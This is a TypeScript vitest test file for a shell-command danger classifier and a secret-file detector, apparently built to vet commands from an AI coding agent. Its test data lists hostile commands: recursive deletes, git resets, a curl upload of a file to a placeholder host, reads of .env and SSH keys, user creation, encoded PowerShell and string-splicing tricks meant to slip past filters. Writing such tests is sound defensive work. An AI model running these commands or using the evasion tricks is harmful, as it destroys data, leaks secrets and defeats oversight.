import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { dangersOf } from '../../src/core/tasks/danger';
import { isSecretFile, mayHaveSecrets } from '../../src/core/tasks/secrets';

const project = 'C:\\Работа\\Сайт';

describe('dangerous commands', () => {
  it.each([
    'npm test', 'npm run build', 'npm install', 'npm install && npm run build', 'git status', 'git add . ; git commit -m "Новый текст"', 'git log --format=%H -5',
    'Get-ChildItem -Recurse src', 'node scripts/build.js', 'dir', 'echo "готово" > итог.txt', 'dotnet build /p:Configuration=Release',
    'Get-Content "C:\\Работа\\Сайт\\readme.md"', 'type C:\\Работа\\Сайт\\src\\x.ts', 'npx tsc --noEmit', 'python main.py', 'mkdir photos', 'npm run format', 'Get-Date -Format yyyy',
  ])('an ordinary one: %s', (command) => {
    expect(dangersOf(command, project)).toEqual([]);
  });

  it.each([
    ['delete', 'Remove-Item -Recurse dist'], ['delete', 'rm -rf .'], ['delete', 'cd src; del *.*'], ['delete', 'cmd /c rd /s /q x'], ['delete', 'ri x'], ['delete', 'dir | ri'],
    ['delete', 'npm test && rimraf dist'], ['delete', 'git reset --hard'], ['delete', 'git clean -fdx'], ['delete', 'git -C sub checkout .'], ['delete', 'git branch -D old'], ['delete', 'git stash drop'],
    ['delete', '[IO.File]::Delete("x")'], ['delete', 'robocopy a b /MIR'], ['delete', 'find . -name x -delete'], ['delete', 'REMOVE-ITEM x'], ['delete', 'r`m x'], ['delete', "r''m x"], ['delete', "& 'rm' x"], ['delete', 'npm test\nrm x'],
    ['send', 'git push'], ['send', 'git push --force'], ['send', 'curl https://x.example -d @data.txt'], ['send', 'iwr x.example'], ['send', 'npm publish'], ['send', 'scp a b:'], ['send', '(New-Object Net.WebClient).DownloadString("x")'], ['send', 'copy a.txt \\\\server\\share\\'],
    ['system', 'reg add HKCU\\Software\\x'], ['system', 'Stop-Process -Name node'], ['system', 'taskkill /f /im x.exe'], ['system', 'schtasks /create'], ['system', 'shutdown /s'], ['system', 'npm install -g x'], ['system', 'winget install x'], ['system', 'net user x y /add'], ['system', 'format d:'], ['system', 'Set-ExecutionPolicy Bypass'], ['system', 'git config --global user.name x'],
    ['secret', 'type .env'], ['secret', 'cat .env.local'], ['secret', 'gc src/config/.env'], ['secret', 'type keys\\server.pem'], ['secret', 'cat ~/.ssh/id_rsa'], ['secret', 'type ".e"nv'],
    ['outside', 'type ..\\other\\x.txt'], ['outside', 'echo 1 > ..\\x.txt'], ['outside', 'cd ..'], ['outside', 'dir C:\\Users'], ['outside', 'dir "C:\\Program Files\\x"'], ['outside', 'dir C:\\Работа'], ['outside', 'dir "C:\\Работа\\Сайт 2"'], ['outside', 'ls ~'], ['outside', 'dir $env:USERPROFILE'], ['outside', 'dir %APPDATA%'], ['outside', 'type \\Windows\\win.ini'], ['outside', 'cat /Users/x/y'], ['outside', 'copy a.txt d:'],
    ['hidden', 'iex $x'], ['hidden', 'powershell -enc SQBFAFgA'], ['hidden', 'node -e "x"'], ['hidden', 'python -c "x"'], ['hidden', '& $command'], ['hidden', '&("r"+"m") x'], ['hidden', "('r'+'m')"], ['hidden', 'cmd /c x.bat'], ['hidden', 'Start-Process x'], ['hidden', '[char]114'],
    ['hidden', 'echo {} > opencode.json'], ['hidden', 'copy x.js .opencode\\plugin\\'], ['hidden', 'echo x > .git/hooks/pre-commit'],
  ])('%s: %s', (danger, command) => {
    expect(dangersOf(command, project)).toContain(danger);
  });
});

describe('files with passwords', () => {
  it.each(['.env', '.env.local', 'prod.env', '.ENV', 'server.pem', 'id_ed25519', 'credentials.json', '.npmrc', 'C:\\x\\.aws\\credentials'])('knows %s', (path) => { expect(isSecretFile(path)).toBe(true); });
  it.each(['environment.ts', 'env.d.ts', 'keyboard.ts', 'readme.md'])('does not suspect %s', (path) => { expect(isSecretFile(path)).toBe(false); });

  it('looks through a folder, and in doubt says "yes"', async () => {
    const folder = mkdtempSync(join(tmpdir(), 'секреты '));
    try {
      mkdirSync(join(folder, 'a', 'b'), { recursive: true });
      writeFileSync(join(folder, 'a', 'b', 'x.txt'), '');
      expect(await mayHaveSecrets(folder)).toBe(false);
      expect(await mayHaveSecrets(folder, 2)).toBe(true);
      expect(await mayHaveSecrets(join(folder, 'нет'))).toBe(true);
      writeFileSync(join(folder, 'a', 'b', '.env'), '');
      expect(await mayHaveSecrets(folder)).toBe(true);
      expect(await mayHaveSecrets(join(folder, 'a', 'b', 'x.txt'))).toBe(false);
    } finally {
      await rm(folder, { recursive: true, force: true });
    }
  });
});
